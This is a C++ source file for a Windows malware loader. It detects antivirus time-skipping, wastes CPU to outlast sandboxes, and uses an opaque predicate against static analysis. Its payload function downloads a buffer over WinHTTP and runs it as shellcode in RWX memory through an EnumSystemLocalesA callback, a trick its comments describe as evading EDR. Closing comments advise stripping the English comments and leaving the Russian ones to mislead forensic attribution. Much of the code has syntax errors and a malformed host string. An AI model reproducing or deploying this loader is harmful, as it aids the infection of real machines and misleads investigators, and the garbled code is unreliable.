
// добро пожаловать, товарищ

//Time Skipping
//Used to see if AV is using time skipping to speed up time to simulate execution
//also does a lot of math to "waste time so AVs can let go
//wasting time and resources with inefficient math is a great way to bypass EV

#include <iostram>
using namespace std;
#include <Windows.h>
#include <chrono>
using namespace std::chrono;
#include <cmath>
#include <winhttp.h>
#include <vector>

// link winhttp library
#pragma comment(lib, "winhttp.lib")

// Теперь о веселье

int youknowwhat() {
    int* ptrA = new int(42);
    int* ptrB = new int(42);

    // Opaque Predicate: Two separate heap allocations will never share the same address
    if (ptrA == ptrB) {
        std::cout << "Unreachable junk branch\n";
    } else {
        std::cout << "Actual execution path\n";
    }

    delete ptrA;
    delete ptrB;
    return 0;
}
//Opaque Predicates make static debugging much harder.


int TickleMeElmo() {
    DWORD tick1;
    tick1 =GetTickCount();
    Sleep(2000);
    if((GetTickCount() - tick1) >1980)
      return False;
    else
     return True;
}

bool isPrime(unsigned long long n) {
//reduce efficiency to bog down CPU
     if (n < 2) return false;               // eliminating numbers less than 2
     if n % 2 == 0 && n != 2) return false //reject even numbers except 2
     for (unsigned long long i =3; 
          i <= std::sqrt(n);
          i +=2)
     {
          if (n % i == 0) return false; //if it is divisible, n is not prime
     }
     return true; // if nothing is found return prime
}

void Shart()
{
    unsigned long long count = 0;
    for (unsigned long long i = 0;
        i < 35000000ULL;
        i++ {
        if (isPrime(i)) {
            ++count;
        }
}
std:cout << "found" << count << " primes. " <<std::endl

int main()
{
     cout << "Before Sleep \n";

//A different Way to look for time skipping
    //auto start = high_resolution_clock::now();
//std:Sleep(2000);
//    auto stop = high_resolution_clock::now();
//    auto duration = duration_cast<milliseconds>(stop - start);
//    unsigned int dwDuration = duration.count();
//    if (dw <2000) {
//        cout << "Time Skip Detected";
//        return 0;
//    }

//calls the ticklemeelmos time function

      if (TickleMeElmo() == TRUE) {
         return 0;
      }

//calls the math function
Shart();

cout << "After Sleep";
}

//Instead of Time skipping using CPU heavy algorithm to bog down


//Это основная функция.
//may want to change this to main function
int payload () {

    HINTERNET hSession = WinHttpOpen(L"Mozilla/5.0 (Windows NT 6.1; WOW64; Trident/7.0; rv:11.0) like Gecko",
        WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
		    WINHTTP_NO_PROXY_NAME,
		    WINHTTP_NO_PROXY_BYPASS, 0);
  
  //Retrieves location - note change port if not 443 if you are hosting somewhere else
   HINTERNET hConnect = WinHttpConnect(hSession, L"://github.com/jwfawcett/WindowsStagingProject", INTERNET_DEFAULT_HTTPS_PORT, 0);

  //Retrieves Path
   HINTERNET hRequest = WinHttpOpenRequest(
     hConnect, 
     L"GET",                        // HTTP verb (GET, POST, etc.)
     L"/v1/users",                  // The path part of the URL (use L"/" if none)
     NULL, 
     WINHTTP_NO_REFERER, 
     WINHTTP_DEFAULT_ACCEPT_TYPES, 
     WINHTTP_FLAG_SECURE            // Required for HTTPS
    );

     BOOL bResults = WinHttpSendRequest(hRequest,
		WINHTTP_NO_ADDITIONAL_HEADERS, 0,
		WINHTTP_NO_REQUEST_DATA, 0,
		0, 0);
//Recieves Response
	if (bResults)
		bResults = WinHttpReceiveResponse(hRequest, NULL);

	// iniitalize variables
	DWORD dwSize = 0;
	DWORD dwDownloaded = 0;
	std::vector<char> buffer;
	BOOL bDone = FALSE;

	if (bResults) {
		do {

			dwSize = 0;
			
			if (!WinHttpQueryDataAvailable(hRequest, &dwSize)) {
				// handle error here.
				break;
			}

			if (dwSize == 0) break;

			buffer.resize(dwSize);

			ZeroMemory(&buffer[0], dwSize);

			if (!WinHttpReadData(hRequest, (LPVOID)&buffer[0], dwSize, &dwDownloaded)) {
				break;
			}

		} while (dwSize > 0);

//		void* exec = VirtualAlloc(
//			0,
//			buffer.size() + 1,
//			MEM_COMMIT | MEM_RESERVE,
//			PAGE_EXECUTE_READWRITE);

	
//		memcpy(
//			exec,
//			buffer.data(),
//			buffer.size());

//		((void(*)())exec)();

// This method replaces lines 147 through 159 - This has a lower EDR detection rate as EnumSystemLocalesA api is not normally used to execute code.

		LPVOID mem = VirtualAlloc(
			0,
			buffer.size() + 1,
			MEM_COMMIT | MEM_RESERVE,
			PAGE_EXECUTE_READWRITE);

	
		memcpy(
			mem,
			buffer.data(),
			buffer.size());

		EnumSystemLocalesA((LOCALE_ENUMPROCA)mem, LCID_INSTALLED);
	
	}

//Closes Handles 
	if (hRequest) WinHttpCloseHandle(hRequest);
	if (hConnect) WinHttpCloseHandle(hConnect);
	if (hSession) WinHttpCloseHandle(hSession);

	return 0;
}
// I may need to encapsulate this function call shart, and then the payload
//please remove all English comments before use. 

//Can I add this for an even lower detection rate?
//LPVOID mem = VirtualAlloc(NULL, len, MEM_COMMIT, PAGE_EXECUTE_READWRITE);
//memcpy(mem, shellcode, len);
// Shellcode executes as a locale enumeration callback
//EnumSystemLocalesA((LOCALE_ENUMPROCA)mem, LCID_INSTALLED);

//replace 147 to 159 with this. Super Excited as I may have figured this out!!!
//		LPVOID mem = VirtualAlloc(
//			0,
//			buffer.size() + 1,
//			MEM_COMMIT | MEM_RESERVE,
//			PAGE_EXECUTE_READWRITE);

	
//		memcpy(
//			mem,
//			buffer.data(),
//			buffer.size());

//		EnumSystemLocalesA((LOCALE_ENUMPROCA)mem, LCID_INSTALLED);
	


//Это мой проект
//Leave Russian Comments for Forensic Evasion
